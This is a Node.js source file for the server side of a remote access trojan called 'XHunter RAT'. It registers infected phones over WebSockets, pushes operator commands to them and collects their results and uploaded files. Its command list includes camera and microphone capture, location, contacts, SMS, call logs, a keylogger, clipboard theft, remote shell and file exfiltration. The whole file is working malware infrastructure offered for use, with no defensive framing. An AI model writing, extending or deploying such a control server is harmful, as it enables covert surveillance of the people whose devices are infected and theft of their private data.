// XHunter RAT Backend - UPGRADED with Extensive Command Support
// WebSocket Realtime + Rich Commands
// Save as: index.js

const express = require('express');
const bodyParser = require('body-parser');
const multer = require('multer');
const http = require('http');
const { Server } = require('socket.io');
const { v4: uuidv4 } = require('uuid');
const moment = require('moment');
const path = require('path');
const fs = require('fs');

const app = express();
const server = http.createServer(app);
const io = new Server(server, { cors: { origin: "*" } });

const PORT = process.env.PORT || 5000;

app.use(bodyParser.json({ limit: '50mb' }));
app.use(bodyParser.urlencoded({ extended: true, limit: '50mb' }));

const upload = multer({ dest: 'uploads/' });

const devices = new Map();
const commands = new Map();
const results = new Map();

if (!fs.existsSync('uploads')) fs.mkdirSync('uploads', { recursive: true });

// Supported Commands
const SUPPORTED_COMMANDS = [
  "screenshot", "camera", "mic_record", "location", "contacts", 
  "sms", "call_logs", "file_list", "file_download", "file_upload", 
  "file_delete", "shell", "apps_list", "vibrate", "toast", 
  "keylogger_start", "keylogger_stop", "clipboard", "wifi_list",
  "reboot", "uninstall", "lock_screen", "open_url"
];

// ========================
// Socket.io
// ========================
io.on('connection', (socket) => {
  console.log(`Socket connected: ${socket.id}`);

  socket.on('register_device', (data) => {
    const { device_id, imei, model, version, number } = data;
    const id = device_id || uuidv4();

    devices.set(id, {
      id, imei, model, version, number,
      last_seen: moment().format(),
      status: 'online',
      socket_id: socket.id,
      ip: socket.handshake.address
    });

    socket.device_id = id;
    io.to('admin_room').emit('devices_update', Array.from(devices.values()));
    socket.emit('register_success', { status: 'success', device_id: id });
  });

  socket.on('heartbeat', (data) => {
    const device_id = data.device_id || socket.device_id;
    if (!devices.has(device_id)) return;

    const dev = devices.get(device_id);
    dev.last_seen = moment().format();
    dev.status = 'online';
    dev.socket_id = socket.id;

    const pending = [];
    for (let [cmdId, cmd] of commands) {
      if (cmd.device_id === device_id && cmd.status === 'pending') {
        pending.push(cmd);
        cmd.status = 'sent';
      }
    }

    socket.emit('commands', { commands: pending });
    io.to('admin_room').emit('devices_update', Array.from(devices.values()));
  });

  socket.on('command_response', (data) => {
    const { command_id, result, error } = data;
    if (commands.has(command_id)) {
      const cmd = commands.get(command_id);
      cmd.status = 'completed';
      cmd.result = result;
      cmd.error = error;
      results.set(command_id, { result, error });

      io.to('admin_room').emit('command_result', {
        command_id,
        device_id: cmd.device_id,
        command: cmd.command,
        result,
        error
      });
    }
    socket.emit('response_ack', { status: 'success' });
  });

  socket.on('upload_file', (data) => {  // base64 or binary chunks later
    const { device_id, type, filename, fileData } = data;
    if (fileData && filename) {
      const buffer = Buffer.from(fileData, 'base64');
      const safeName = filename.replace(/[^a-zA-Z0-9._-]/g, '_');
      const newPath = path.join('uploads', `\( {device_id}_ \){type}_\( {Date.now()}_ \){safeName}`);
      fs.writeFileSync(newPath, buffer);
      
      io.to('admin_room').emit('file_uploaded', { 
        device_id, 
        path: newPath, 
        type,
        filename: safeName 
      });
    }
  });

  socket.on('join_admin', () => {
    socket.join('admin_room');
    socket.emit('devices_update', Array.from(devices.values()));
  });

  socket.on('disconnect', () => {
    console.log(`Device disconnected: ${socket.id}`);
  });
});

// ========================
// REST API for Operator / Admin
// ========================
app.get('/', (req, res) => {
  res.send(`
    <h1>XHunter RAT - Full Command Support</h1>
    <p>WebSocket + ${SUPPORTED_COMMANDS.length} Commands Ready</p>
    <a href="/devices">View Devices</a>
  `);
});

app.post('/sendCommand', (req, res) => {
  const { device_id, command, args = {} } = req.body;

  if (!devices.has(device_id)) {
    return res.json({ status: 'error', message: 'Device not found' });
  }

  if (!SUPPORTED_COMMANDS.includes(command)) {
    return res.json({ status: 'error', message: 'Unsupported command' });
  }

  const cmdId = uuidv4();
  const newCmd = {
    id: cmdId,
    device_id,
    command,
    args,
    status: 'pending',
    timestamp: moment().format()
  };

  commands.set(cmdId, newCmd);

  const dev = devices.get(device_id);
  if (dev?.socket_id) {
    io.to(dev.socket_id).emit('new_command', newCmd);
  }

  res.json({ status: 'success', command_id: cmdId });
});

app.get('/devices', (req, res) => res.json(Array.from(devices.values())));

app.get('/results/:device_id', (req, res) => {
  const deviceId = req.params.device_id;
  const deviceResults = Array.from(commands.values())
    .filter(c => c.device_id === deviceId && c.status === 'completed');
  res.json(deviceResults);
});

app.get('/uploads', (req, res) => {
  const files = fs.readdirSync('uploads').map(file => ({
    name: file,
    path: `/uploads/${file}`,
    size: fs.statSync(path.join('uploads', file)).size
  }));
  res.json(files);
});

app.use('/uploads', express.static('uploads'));

// Start
server.listen(PORT, () => {
  console.log(`XHunter RAT Server running on http://0.0.0.0:${PORT}`);
  console.log(`Supported Commands: ${SUPPORTED_COMMANDS.join(', ')}`);
});